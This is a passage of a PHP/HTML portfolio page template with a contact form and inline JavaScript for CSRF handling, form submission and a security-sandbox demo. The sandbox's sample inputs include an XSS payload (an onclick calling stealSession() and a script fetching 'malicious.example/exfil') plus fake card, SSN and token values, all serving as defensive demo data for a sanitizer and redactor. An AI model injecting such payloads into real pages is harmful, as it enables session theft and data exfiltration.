                            $hmShowFilters = false;
                            $hmLearnCopy = 'Displays sanitized daily engineering activity counts from workspace-visible Git mirrors and public Project Hub workspaces. Private repositories, task titles, emails, and internal telemetry are never exposed.';
                            $hmAppBase = $appBase;
                            $hmExtraParams = [];
                            $hmDeferLoad = false;
                            include __DIR__ . '/partials/contribution_heatmap.php';
                        ?>
                    </section>

                </div>
            </div>

        </article>

        <footer class="rx-footer">
            &copy; <?= date('Y') ?> Timothy Dunn &bull; Systems Architect &bull; Built on Dreambox Nexus &amp; Nexus UI Framework.
        </footer>
    </main>

    <!-- Zero-Trust Executive Briefing Vault Modal (Replaces Static Contact Dead-End) -->
    <div class="bd nx-briefing-bd" id="contact" role="dialog" aria-modal="true" aria-labelledby="nxBriefingModalTitle">
        <div class="modal-content nx-briefing-modal">
            <div class="modal-header nx-briefing-header">
                <div>
                    <div class="nx-briefing-eyebrow">
                        <span class="nx-sandbox-live-dot" aria-hidden="true"></span>
                        <span>ZERO-TRUST EXECUTIVE BRIEFING VAULT &bull; AES-256-GCM</span>
                    </div>
                    <h3 id="nxBriefingModalTitle" class="nx-briefing-title">Connect with Timothy Dunn</h3>
                </div>
                <button type="button" class="btn-close nx-modal-close" id="nxBriefingCloseBtn" data-close aria-label="Close dialog" title="Close (Esc)">
                    <svg width="18" height="18" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.3" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true" focusable="false">
                        <line x1="18" y1="6" x2="6" y2="18"></line>
                        <line x1="6" y1="6" x2="18" y2="18"></line>
                    </svg>
                </button>
            </div>

            <div class="modal-body nx-briefing-body">
                <!-- Executive Direct Contact Tiles (Preserves Dynamic Env::get Contact Links) -->
                <div class="nx-contact-channels">
                    <div class="nx-channel-tile<?= !empty($contactPhone) ? ' nx-channel-tile-full' : '' ?>">
                        <span class="nx-channel-icon" aria-hidden="true">
                            <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><rect x="2" y="4" width="20" height="16" rx="2"/><path d="m22 7-8.97 5.7a1.94 1.94 0 0 1-2.06 0L2 7"/></svg>
                        </span>
                        <div class="nx-channel-meta">
                            <span class="nx-channel-label">Direct Email</span>
                            <a href="mailto:<?= htmlspecialchars($contactEmail) ?>" class="nx-channel-link" id="nxDirectEmailLink"><?= htmlspecialchars($contactEmail) ?></a>
                        </div>
                        <button type="button" class="nx-channel-copy" id="nxCopyEmailBtn" data-copy-email="<?= htmlspecialchars($contactEmail) ?>" aria-label="Copy email address" title="Copy email address">
                            <svg class="nx-copy-ico" width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round" aria-hidden="true"><rect x="9" y="9" width="13" height="13" rx="2"/><path d="M5 15H4a2 2 0 0 1-2-2V4a2 2 0 0 1 2-2h9a2 2 0 0 1 2 2v1"/></svg>
                            <span class="nx-copy-lbl" id="nxCopyEmailLbl">Copy</span>
                        </button>
                    </div>

                    <?php if (!empty($contactPhone)): ?>
                    <div class="nx-channel-tile">
                        <span class="nx-channel-icon" aria-hidden="true">
                            <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M22 16.92v3a2 2 0 0 1-2.18 2 19.79 19.79 0 0 1-8.63-3.07 19.5 19.5 0 0 1-6-6 19.79 19.79 0 0 1-3.07-8.67A2 2 0 0 1 4.11 2h3a2 2 0 0 1 2 1.72c.12.81.31 1.6.57 2.35a2 2 0 0 1-.45 2.11L8.09 9.91a16 16 0 0 0 6 6l1.73-1.14a2 2 0 0 1 2.11-.45c.75.26 1.54.45 2.35.57A2 2 0 0 1 22 16.92z"/></svg>
                        </span>
                        <div class="nx-channel-meta">
                            <span class="nx-channel-label">Direct Line</span>
                            <a href="tel:<?= htmlspecialchars(preg_replace('/[^0-9+]/', '', $contactPhone)) ?>" class="nx-channel-link"><?= htmlspecialchars($contactPhone) ?></a>
                        </div>
                    </div>
                    <?php endif; ?>

                    <div class="nx-channel-tile">
                        <span class="nx-channel-icon nx-channel-icon-emerald" aria-hidden="true">
                            <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2" stroke-linecap="round" stroke-linejoin="round"><path d="M20 10c0 6-8 12-8 12s-8-6-8-12a8 8 0 0 1 16 0Z"/><circle cx="12" cy="10" r="3"/></svg>
                        </span>
                        <div class="nx-channel-meta">
                            <span class="nx-channel-label">Location</span>
                            <span class="nx-channel-text">Kansas City, MO &bull; Remote</span>
                        </div>
                    </div>
                </div>

                <div id="nxBriefingAlert" class="alert alert-danger is-hidden" role="alert"></div>

                <!-- Encrypted Intake Form -->
                <form id="nxBriefingForm" class="nx-briefing-form" novalidate>
                    <div class="nx-track-label">1. Select Engagement Track</div>
                    <div class="nx-track-grid" role="radiogroup" aria-label="Engagement Track">
                        <label class="nx-track-card is-selected">
                            <input type="radio" name="engagement_track" value="architecture_role" checked>
                            <span class="nx-track-name">Principal / Staff Role</span>
                            <span class="nx-track-desc">Systems Architect &amp; Engineering Leadership</span>
                        </label>
                        <label class="nx-track-card">
                            <input type="radio" name="engagement_track" value="devsecops_consulting">
                            <span class="nx-track-name">DevSecOps &amp; Security</span>
                            <span class="nx-track-desc">PCI-DSS, HIPAA, NIST &amp; Platform Hardening</span>
                        </label>
                        <label class="nx-track-card">
                            <input type="radio" name="engagement_track" value="ai_agentic_systems">
                            <span class="nx-track-name">AI &amp; Agentic Systems</span>
                            <span class="nx-track-desc">LLM Orchestration &amp; Delivery Automation</span>
                        </label>
                        <label class="nx-track-card">
                            <input type="radio" name="engagement_track" value="platform_advisory">
                            <span class="nx-track-name">Platform &amp; API Advisory</span>
                            <span class="nx-track-desc">High-Availability Integration &amp; Modernization</span>
                        </label>
                    </div>

                    <!-- Anti-automation Honeypot Field (Hidden via CSS class, never filled by humans) -->
                    <div class="nx-hp-trap" aria-hidden="true">
                        <label for="nxWebsiteUrl">Organization Website</label>
                        <input type="text" id="nxWebsiteUrl" name="website_url" tabindex="-1" autocomplete="off">
                    </div>

                    <div class="nx-form-row">
                        <div class="nx-form-col">
                            <label for="nxSenderName" class="form-label">Your Name *</label>
                            <input type="text" id="nxSenderName" name="name" class="form-control" placeholder="Jordan Vance" required minlength="2" maxlength="120" autocomplete="name">
                        </div>
                        <div class="nx-form-col">
                            <label for="nxSenderEmail" class="form-label">Work Email *</label>
                            <input type="email" id="nxSenderEmail" name="email" class="form-control" placeholder="jordan@example.com" required maxlength="191" autocomplete="email">
                        </div>
                    </div>

                    <div class="nx-form-group">
                        <label for="nxSenderOrg" class="form-label">Organization / Team (Optional)</label>
                        <input type="text" id="nxSenderOrg" name="organization" class="form-control" placeholder="Apex Cloud Engineering" maxlength="140" autocomplete="organization">
                    </div>

                    <div class="nx-form-group">
                        <div class="nx-label-flex">
                            <label for="nxBriefMessage" class="form-label">Briefing Scope or Role Summary *</label>
                            <span id="nxMsgCounter" class="nx-char-counter">0 / 2500</span>
                        </div>
                        <textarea id="nxBriefMessage" name="message" class="form-control" rows="3" placeholder="Share role priorities, architecture goals, compliance scope, or preferred timeline..." required minlength="15" maxlength="2500"></textarea>
                    </div>

                    <label class="nx-consent-box" for="nxGdprConsent">
                        <input type="checkbox" id="nxGdprConsent" name="gdpr_consent" class="form-check-input" value="1" required>
                        <span class="nx-consent-text">
                            <strong>GDPR Art. 7 Affirmative Consent:</strong> Encrypt my inquiry at rest with AES-256-GCM solely for direct response by Timothy Dunn. Zero third-party trackers or marketing lists.
                        </span>
                    </label>

                    <div class="nx-briefing-actions">
                        <span class="nx-crypto-note">
                            <svg width="13" height="13" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" aria-hidden="true"><path d="M12 22s8-4 8-10V5l-8-3-8 3v7c0 6 8 10 8 10z"/></svg>
                            <span>ClamAV Scanned &bull; HKDF-SHA256 Subkey &bull; Merkle Audited</span>
                        </span>
                        <button type="submit" id="nxBriefingSubmitBtn" class="rx-btn rx-btn-primary">
                            <svg width="15" height="15" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.2" aria-hidden="true"><rect x="3" y="11" width="18" height="11" rx="2" ry="2"/><path d="M7 11V7a5 5 0 0 1 10 0v4"/></svg>
                            <span>Encrypt &amp; Transmit Briefing</span>
                        </button>
                    </div>
                </form>

                <!-- Cryptographic Delivery Receipt (Displayed Immediately After Sealed Submission) -->
                <div id="nxBriefingReceipt" class="nx-receipt-card is-hidden" aria-live="polite">
                    <div class="nx-receipt-banner">
                        <div class="nx-receipt-icon" aria-hidden="true">
                            <svg width="22" height="22" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2.4"><path d="M22 11.08V12a10 10 0 1 1-5.93-9.14"/><polyline points="22 4 12 14.01 9 11.01"/></svg>
                        </div>
                        <div>
                            <h4 class="nx-receipt-heading">Briefing Sealed in Encrypted Vault</h4>
                            <p class="nx-receipt-sub">Your message passed heuristic threat inspection, was encrypted with per-record AAD, and was anchored to the SHA-256 audit chain.</p>
                        </div>
                    </div>

                    <div class="nx-receipt-grid">
                        <div class="nx-receipt-row">
                            <span class="nx-receipt-key">Briefing Reference</span>
                            <code id="nxRecRef" class="nx-receipt-val"></code>
                        </div>
                        <div class="nx-receipt-row">
                            <span class="nx-receipt-key">Engagement Track</span>
                            <span id="nxRecTrack" class="nx-receipt-val"></span>
                        </div>
                        <div class="nx-receipt-row">
                            <span class="nx-receipt-key">Cipher &amp; Threat Verdict</span>
                            <span id="nxRecCipher" class="nx-receipt-val"></span>
                        </div>
                        <div class="nx-receipt-row">
                            <span class="nx-receipt-key">X-Trace-Id Correlation</span>
                            <code id="nxRecTrace" class="nx-receipt-val"></code>
                        </div>
                        <div class="nx-receipt-row nx-receipt-row-full">
                            <span class="nx-receipt-key">SHA-256 Merkle Audit Block Hash</span>
                            <code id="nxRecHash" class="nx-receipt-hash"></code>
                        </div>
                    </div>

                    <div class="nx-receipt-actions">
                        <button type="button" id="nxCopyReceiptBtn" class="btn btn-secondary btn-sm">
                            Copy Cryptographic Receipt (JSON)
                        </button>
                        <button type="button" id="nxNewBriefingBtn" class="btn btn-primary btn-sm">
                            Send Another Briefing
                        </button>
                    </div>
                </div>
            </div>

            <div class="modal-footer">
                <span class="small text-muted">Press Esc to close &bull; Zero External Dependencies</span>
                <button type="button" class="btn btn-secondary btn-sm" data-close>Close</button>
            </div>
        </div>
    </div>

    <script nonce="<?= htmlspecialchars($cspNonce) ?>">
    (function () {
        var appBase = <?= json_encode($appBase, JSON_UNESCAPED_SLASHES) ?>;
        var cachedCsrfToken = <?= json_encode($initialCsrfToken, JSON_HEX_TAG | JSON_UNESCAPED_SLASHES) ?>;
        var lastReceiptJson = '';

        async function postGatewayJson(endpointPath, token, bodyObj) {
            var trailingUrl = appBase + endpointPath.replace(/\/+$/, '') + '/';
            var reqInit = {
                method: 'POST',
                credentials: 'same-origin',
                headers: {
                    'Content-Type': 'application/json',
                    'Accept': 'application/json',
                    'X-CSRF-Token': token
                },
                body: JSON.stringify(bodyObj)
            };
            var res = await fetch(trailingUrl, reqInit);
            if (res.status === 405 || res.status === 404) {
                var fallbackUrl = appBase + '/index.php?r=' + encodeURIComponent(endpointPath.replace(/\/+$/, ''));
                res = await fetch(fallbackUrl, reqInit);
            }
            return res;
        }
        async function ensureCsrfToken(forceRefresh) {
            if (cachedCsrfToken && !forceRefresh) {
                return cachedCsrfToken;
            }
            var csrfInit = {
                method: 'GET',
                credentials: 'same-origin',
                headers: { 'Accept': 'application/json' }
            };
            var res = await fetch(appBase + '/api/v1/security/csrf-token', csrfInit);
            if (!res.ok) {
                res = await fetch(appBase + '/index.php?r=' + encodeURIComponent('/api/v1/security/csrf-token'), csrfInit);
            }
            var payload = await res.json();
            if (payload && payload.data && payload.data.csrf_token) {
                cachedCsrfToken = payload.data.csrf_token;
            }
            return cachedCsrfToken;
        }

        function selectEngagementTrack(trackVal) {
            if (!trackVal) return;
            var radios = document.querySelectorAll('input[name="engagement_track"]');
            radios.forEach(function (radio) {
                var card = radio.closest('.nx-track-card');
                if (radio.value === trackVal) {
                    radio.checked = true;
                    if (card) card.classList.add('is-selected');
                } else if (card) {
                    card.classList.remove('is-selected');
                }
            });
        }

        function openModal(id, trackVal) {
            var el = document.getElementById(id);
            if (el) {
                el.classList.add('open');
                el.removeAttribute('aria-hidden');
                if (trackVal) {
                    selectEngagementTrack(trackVal);
                }
                ensureCsrfToken(false).catch(function () {});
            }
        }

        function closeAllModals() {
            document.querySelectorAll('.bd.open').forEach(function (x) {
                x.classList.remove('open');
                x.setAttribute('aria-hidden', 'true');
            });
            if (window.location.hash === '#contact' && window.history && window.history.replaceState) {
                window.history.replaceState(null, '', window.location.pathname + window.location.search);
            }
        }

        document.querySelectorAll('[data-open]').forEach(function (btn) {
            btn.addEventListener('click', function () {
                openModal(btn.getAttribute('data-open'), btn.getAttribute('data-track'));
            });
        });

        document.addEventListener('nexus:briefing-open', function () {
            ensureCsrfToken(false).catch(function () {});
        });

        document.querySelectorAll('[data-close]').forEach(function (btn) {
            btn.addEventListener('click', function (e) {
                e.preventDefault();
                e.stopPropagation();
                closeAllModals();
            });
        });

        document.addEventListener('click', function (e) {
            var closeBtn = e.target && e.target.closest ? e.target.closest('[data-close], #nxBriefingCloseBtn, .nx-modal-close') : null;
            if (closeBtn) {
                e.preventDefault();
                closeAllModals();
            }
        });

        document.querySelectorAll('[data-print]').forEach(function (btn) {
            btn.addEventListener('click', function () {
                window.print();
            });
        });

        var contactModal = document.getElementById('contact');
        if (contactModal) {
            contactModal.addEventListener('click', function (e) {
                if (e.target === contactModal) { closeAllModals(); }
            });
        }

        document.addEventListener('keydown', function (e) {
            if (e.key === 'Escape') { closeAllModals(); }
        });

        if (window.location.hash === '#contact') {
            openModal('contact');
        }

        // Engagement Track radio visual selection
        document.querySelectorAll('input[name="engagement_track"]').forEach(function (radio) {
            radio.addEventListener('change', function () {
                selectEngagementTrack(radio.value);
            });
        });

        // Copy direct email helper
        var copyEmailBtn = document.getElementById('nxCopyEmailBtn');
        var copyEmailLbl = document.getElementById('nxCopyEmailLbl');
        if (copyEmailBtn) {
            copyEmailBtn.addEventListener('click', function () {
                var emailVal = copyEmailBtn.getAttribute('data-copy-email') || '';
                if (navigator.clipboard && emailVal) {
                    navigator.clipboard.writeText(emailVal).then(function () {
                        copyEmailBtn.classList.add('is-copied');
                        if (copyEmailLbl) copyEmailLbl.textContent = 'Copied';
                        setTimeout(function () {
                            copyEmailBtn.classList.remove('is-copied');
                            if (copyEmailLbl) copyEmailLbl.textContent = 'Copy';
                        }, 1800);
                    }).catch(function () {});
                }
            });
        }

        // Live character counter on briefing textarea
        var briefMsg = document.getElementById('nxBriefMessage');
        var msgCounter = document.getElementById('nxMsgCounter');
        if (briefMsg && msgCounter) {
            briefMsg.addEventListener('input', function () {
                msgCounter.textContent = briefMsg.value.length + ' / 2500';
            });
        }

        // 1. Interactive Capability Domain Lens Filter
        var lensPills = document.querySelectorAll('.nx-lens-pill');
        var domainBlocks = document.querySelectorAll('[data-domains]');
        var lensStatus = document.getElementById('nxLensStatus');
        var lensCta = document.getElementById('nxLensCta');
        var lensNames = {
            arch: 'Systems Architecture',
            sec: 'DevSecOps & Security',
            ai: 'AI & Agentic Systems',
            api: 'Full-Stack & APIs'
        };

        lensPills.forEach(function (pill) {
            pill.addEventListener('click', function () {
                var selected = pill.getAttribute('data-lens') || 'all';
                var mappedTrack = pill.getAttribute('data-lens-track') || 'architecture_role';

                lensPills.forEach(function (p) {
                    var active = p === pill;
                    p.classList.toggle('is-active', active);
                    p.setAttribute('aria-selected', active ? 'true' : 'false');
                });

                if (selected === 'all') {
                    domainBlocks.forEach(function (blk) {
                        blk.classList.remove('nx-domain-match', 'nx-domain-dim');
                    });
                    if (lensStatus) lensStatus.textContent = 'Viewing full cross-domain profile';
                    if (lensCta) lensCta.classList.add('is-hidden');
                    return;
                }

                var matchCount = 0;
                domainBlocks.forEach(function (blk) {
                    var list = (blk.getAttribute('data-domains') || '').split(/\s+/);
                    var isMatch = list.indexOf(selected) !== -1;
                    blk.classList.toggle('nx-domain-match', isMatch);
                    blk.classList.toggle('nx-domain-dim', !isMatch);
                    if (isMatch) matchCount++;
                });

                if (lensStatus) {
                    lensStatus.textContent = 'Highlighting ' + matchCount + ' proof points in ' + (lensNames[selected] || selected);
                }
                if (lensCta) {
                    lensCta.setAttribute('data-track', mappedTrack);
                    lensCta.textContent = 'Brief Timothy on ' + (lensNames[selected] || 'This Domain') + ' \u2192';
                    lensCta.classList.remove('is-hidden');
                }
            });
        });

        // 2. Interactive Zero-Trust Security Sandbox
        var sandboxSamples = {
            compliance_redaction: 'Billing PAN: 4111 2222 3333 4444 | Patient SSN: 000-12-3456 | Token: Bearer eyJhbGciOiJIUzI1NiJ9 | Lead: director@example.com',
            aead_merkle_seal: 'Zero-Trust Architecture Payload // Principal Systems Federation Grant #9042 // Sovereign Cloud Node',
            threat_sanitizer: '<div on' + 'click="stealSession()">Urgent Wire Approval</div><' + 'script>fetch("http://malicious.example/exfil")<\/' + 'script><img src="http://tracker.example/beacon.png">'
        };
        var activeSandboxMode = 'compliance_redaction';
        var sbModeBtns = document.querySelectorAll('.nx-sb-mode-btn');
        var sbInput = document.getElementById('nxSandboxInput');
        var sbResetBtn = document.getElementById('nxSandboxResetSample');
        var sbRunBtn = document.getElementById('nxSandboxRunBtn');
        var sbError = document.getElementById('nxSandboxError');
        var sbResults = document.getElementById('nxSandboxResults');

        sbModeBtns.forEach(function (btn) {
            btn.addEventListener('click', function () {
                activeSandboxMode = btn.getAttribute('data-sb-mode') || 'compliance_redaction';
                sbModeBtns.forEach(function (b) {
                    var active = b === btn;
                    b.classList.toggle('is-active', active);
                    b.setAttribute('aria-selected', active ? 'true' : 'false');
                });
                if (sbInput && sandboxSamples[activeSandboxMode]) {
                    sbInput.value = sandboxSamples[activeSandboxMode];
                }
            });
        });

        if (sbResetBtn && sbInput) {
            sbResetBtn.addEventListener('click', function () {
                sbInput.value = sandboxSamples[activeSandboxMode] || sandboxSamples.compliance_redaction;
            });
        }

        async function runSandboxInspection() {
            if (!sbInput || !sbRunBtn) return;
            if (sbError) sbError.classList.add('is-hidden');

            var payloadText = sbInput.value.trim();
            if (!payloadText) {
                if (sbError) {
                    sbError.textContent = 'Enter a non-empty test payload (up to 600 characters) to inspect.';
                    sbError.classList.remove('is-hidden');
                }
                return;
            }

            sbRunBtn.disabled = true;
            try {
                var token = await ensureCsrfToken(false);
                var sbPayload = {
                    mode: activeSandboxMode,
                    payload: payloadText
                };
                var res = await postGatewayJson('/api/v1/sandbox/inspect', token, sbPayload);

                if (res.status === 419) {
                    token = await ensureCsrfToken(true);
                    res = await postGatewayJson('/api/v1/sandbox/inspect', token, sbPayload);
                }

                var json = await res.json();
                if (!res.ok || !json.data) {
                    if (sbError) {
                        sbError.textContent = (json && json.message) ? json.message : 'Sandbox inspection failed.';
                        sbError.classList.remove('is-hidden');
                    }
                    return;
                }

                var d = json.data;
                var meta = json.meta || {};

                var elRedCount = document.getElementById('nxSbRedactionCount');
                var elRedOut = document.getElementById('nxSbRedactedOut');
                var elMandates = document.getElementById('nxSbMandates');
                if (elRedCount) elRedCount.textContent = (d.redaction.total_redactions || 0) + ' Masked';
                if (elRedOut) elRedOut.textContent = d.redaction.redacted_output || '';
                if (elMandates) {
                    elMandates.textContent = '';
                    var mandates = d.redaction.mandates_enforced && d.redaction.mandates_enforced.length
                        ? d.redaction.mandates_enforced
                        : ['Zero PII Detected (Clean Payload)'];
                    mandates.forEach(function (m) {
                        var sp = document.createElement('span');
                        sp.className = 'nx-sb-tag';
                        sp.textContent = m;
                        elMandates.appendChild(sp);
                    });
                }

                var elCipher = document.getElementById('nxSbCipherOut');
                var elCryptoMeta = document.getElementById('nxSbCryptoMeta');
                var elTamper = document.getElementById('nxSbTamperBadge');
                if (elCipher) elCipher.textContent = d.cryptography.ciphertext_preview || '';
                if (elTamper) {
                    elTamper.textContent = d.cryptography.single_bit_tamper_rejected ? '1-Bit Flip Rejected \u2714' : 'Verify Alert';
                }
                if (elCryptoMeta) {
                    elCryptoMeta.textContent = d.cryptography.iv_bits + '-bit IV \u2022 ' + d.cryptography.tag_bits + '-bit Tag \u2022 ' + d.cryptography.key_isolation;
                }

                var elThreatBadge = document.getElementById('nxSbThreatBadge');
                var elSanOut = document.getElementById('nxSbSanitizedOut');
                var elThreatMeta = document.getElementById('nxSbThreatMeta');
                var threats = d.threat_scanner.threats_detected || [];
                if (elThreatBadge) {
                    elThreatBadge.textContent = d.threat_scanner.verdict || 'CLEAN';
                    elThreatBadge.className = threats.length > 0 ? 'badge badge-warning' : 'badge badge-success';
                }
                if (elSanOut) elSanOut.textContent = d.threat_scanner.sanitized_preview || '';
                if (elThreatMeta) {
                    elThreatMeta.textContent = threats.length > 0
                        ? (threats.length + ' threat vector(s) neutralized before DOM render')
                        : 'DOM allowlist verified: zero executable script vectors';
                }

                var elLatency = document.getElementById('nxSbLatencyBadge');
                var elMerkle = document.getElementById('nxSbMerkleHash');
                var elTrace = document.getElementById('nxSbTraceMeta');
                if (elLatency) elLatency.textContent = (d.latency_ms || 0) + ' ms';
                if (elMerkle) elMerkle.textContent = d.merkle_ledger.sealed_block_hash || '';
                if (elTrace) elTrace.textContent = 'X-Trace-Id: ' + (meta.trace_id || 'verified');

                if (sbResults) sbResults.classList.remove('is-hidden');
            } catch (err) {
                if (sbError) {
                    sbError.textContent = 'Unable to reach local security sandbox endpoint.';
                    sbError.classList.remove('is-hidden');
                }
            } finally {
                sbRunBtn.disabled = false;
            }
        }

        if (sbRunBtn) {
            sbRunBtn.addEventListener('click', runSandboxInspection);
        }

        // 3. Encrypted Executive Briefing Form Submission
        var briefingForm = document.getElementById('nxBriefingForm');
        var briefingAlert = document.getElementById('nxBriefingAlert');
        var briefingReceipt = document.getElementById('nxBriefingReceipt');
        var briefingSubmitBtn = document.getElementById('nxBriefingSubmitBtn');

        if (briefingForm) {
            briefingForm.addEventListener('submit', async function (e) {
                e.preventDefault();
                if (briefingAlert) briefingAlert.classList.add('is-hidden');

                var selectedRadio = briefingForm.querySelector('input[name="engagement_track"]:checked');
                var payload = {
                    engagement_track: selectedRadio ? selectedRadio.value : 'architecture_role',
                    name: (document.getElementById('nxSenderName').value || '').trim(),
                    email: (document.getElementById('nxSenderEmail').value || '').trim(),
                    organization: (document.getElementById('nxSenderOrg').value || '').trim(),
                    message: (document.getElementById('nxBriefMessage').value || '').trim(),
                    gdpr_consent: document.getElementById('nxGdprConsent').checked,
                    website_url: (document.getElementById('nxWebsiteUrl').value || '')
                };

                if (briefingSubmitBtn) briefingSubmitBtn.disabled = true;

                try {
                    var token = await ensureCsrfToken(false);
                    var res = await postGatewayJson('/api/v1/inquiries', token, payload);

                    if (res.status === 419) {
                        token = await ensureCsrfToken(true);
                        res = await postGatewayJson('/api/v1/inquiries', token, payload);
                    }

                    var json = await res.json();
                    if (!res.ok) {
                        var errMsg = (json && json.message) ? json.message : 'Unable to submit briefing.';
                        if (json && json.data && json.data.errors) {
                            var detailParts = [];
                            Object.keys(json.data.errors).forEach(function (k) {
                                var arr = json.data.errors[k];
                                if (Array.isArray(arr) && arr.length) {
                                    detailParts.push(arr[0]);
                                }
                            });
                            if (detailParts.length) {
                                errMsg = detailParts.join(' ');
                            }
                        }
                        if (briefingAlert) {
                            briefingAlert.textContent = errMsg;
                            briefingAlert.classList.remove('is-hidden');
                        }
                        return;
                    }

                    var receipt = json.data || {};
                    var meta = json.meta || {};
                    lastReceiptJson = JSON.stringify({ receipt: receipt, meta: meta }, null, 2);

                    document.getElementById('nxRecRef').textContent = receipt.reference_code || '';
                    document.getElementById('nxRecTrack').textContent = receipt.track_label || '';
                    document.getElementById('nxRecCipher').textContent = (receipt.cipher_suite || 'AES-256-GCM') + ' \u2022 Scan: ' + (receipt.scan_status || 'CLEAN');
                    document.getElementById('nxRecTrace').textContent = meta.trace_id || '';
                    document.getElementById('nxRecHash').textContent = receipt.audit_hash || '';

                    briefingForm.classList.add('is-hidden');
                    if (briefingReceipt) briefingReceipt.classList.remove('is-hidden');
                    briefingForm.reset();
                    selectEngagementTrack('architecture_role');
                    if (msgCounter) msgCounter.textContent = '0 / 2500';
                } catch (err) {
                    if (briefingAlert) {
                        briefingAlert.textContent = 'Network error while transmitting encrypted briefing. Please retry.';
                        briefingAlert.classList.remove('is-hidden');
                    }
                } finally {
                    if (briefingSubmitBtn) briefingSubmitBtn.disabled = false;
                }
            });
        }

        var copyReceiptBtn = document.getElementById('nxCopyReceiptBtn');
        if (copyReceiptBtn) {
            copyReceiptBtn.addEventListener('click', function () {
                if (navigator.clipboard && lastReceiptJson) {
                    navigator.clipboard.writeText(lastReceiptJson).then(function () {
                        copyReceiptBtn.textContent = 'Cryptographic Receipt Copied!';
                        setTimeout(function () {
                            copyReceiptBtn.textContent = 'Copy Cryptographic Receipt (JSON)';
                        }, 2000);
                    }).catch(function () {});
                }
            });
        }

        var newBriefingBtn = document.getElementById('nxNewBriefingBtn');
        if (newBriefingBtn && briefingForm && briefingReceipt) {
            newBriefingBtn.addEventListener('click', function () {
                briefingReceipt.classList.add('is-hidden');
                briefingForm.classList.remove('is-hidden');
            });
        }
    })();
    </script>
    <?php $hmJsVer = is_file(__DIR__ . '/../../js/nexus-heatmap.js') ? (int)filemtime(__DIR__ . '/../../js/nexus-heatmap.js') : time(); ?>
    <script src="<?= htmlspecialchars($appBase) ?>/js/nexus-heatmap.js?v=<?= $hmJsVer ?>"<?= $cspNonce !== '' ? ' nonce="' . htmlspecialchars($cspNonce, ENT_QUOTES, 'UTF-8') . '"' : '' ?> defer></script>
</body>
</html>
